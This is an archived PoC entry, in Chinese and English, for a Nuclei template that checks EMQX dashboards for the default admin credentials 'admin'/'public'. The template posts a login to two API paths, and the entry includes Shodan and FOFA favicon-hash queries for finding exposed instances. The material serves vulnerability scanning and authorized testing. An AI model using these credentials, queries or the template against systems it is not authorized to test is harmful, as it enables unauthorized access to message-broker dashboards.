---
title: 'emqx-default-login: Emqx Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Emqx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/emqx/emqx-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-dqDpbMeEMQM9umqIy4fFvBLYkNn2S8IKwOAzeW6SNhh0qsNyy1uWYEQiaSVQAt43vRUX89d_8P5DfjT
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/emqx/emqx-default-login.yaml
- https://github.com/emqx/emqx/discussions/6901
- https://docs.emqx.com/en/emqx/latest/dashboard/introduction.html
- https://docs.emqx.com/en/emqx/latest/getting-started/getting-started.html
- https://techoverflow.net/2022/09/27/what-is-the-emqx-default-username-password/
- https://github.com/emqx/emqx/issues/8627
- https://docs.emqx.com/en/emqx/latest/configuration/dashboard.html
- https://s4e.io/tools/emqx-default-login-scanner
---

# emqx-default-login: Emqx Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-dqDpbMeEMQM9umqIy4fFvBLYkNn2S8IKwOAzeW6SNhh0qsNyy1uWYEQiaSVQAt43vRUX89d_8P5DfjT) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Emqx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Emqx default admin credentials were discovered.shodan: http.favicon.hash:"-670975485"fofa: icon_hash="-670975485"

## PoC

```yaml
id: emqx-default-login

info:
  name: Emqx Default Admin Login
  author: For3stCo1d
  severity: high
  description: Emqx default admin credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
    shodan-query: http.favicon.hash:"-670975485"
  tags: emqx,default-login,vuln

variables:
  username: "admin"
  password: "public"

http:
  - raw:
      - |
        POST {{path}} HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}"}

    attack: clusterbomb
    payloads:
      path:
        - "/api/v4/auth"
        - "/api/v5/login"

    matchers-condition: or
    matchers:
      - type: dsl
        dsl:
          - body == "{\"code\":0}"
          - status_code == 200
        condition: and

      - type: dsl
        dsl:
          - contains(body, "\"token\":") && contains(body, "\"license\":")
          - contains(content_type, 'application/json')
          - status_code == 200
        condition: and
# digest: 4a0a004730450221009ff107065f18c162d30b03d24387b2b0cc5a5bced13f53b652b1bc60d01d52d702207be130bcc77dad26716772ae1cc982b2dffcda4f474294e79f13afb5cec2c02d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_emqx-default-login-emqx-default-admin-login.yaml`](../../pocs/2025/2025_emqx-default-login-emqx-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/emqx/emqx-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/emqx/emqx-default-login.yaml
- https://github.com/emqx/emqx/discussions/6901
- https://docs.emqx.com/en/emqx/latest/dashboard/introduction.html
- https://docs.emqx.com/en/emqx/latest/getting-started/getting-started.html
- https://techoverflow.net/2022/09/27/what-is-the-emqx-default-username-password/
- https://github.com/emqx/emqx/issues/8627
- https://docs.emqx.com/en/emqx/latest/configuration/dashboard.html
- https://s4e.io/tools/emqx-default-login-scanner
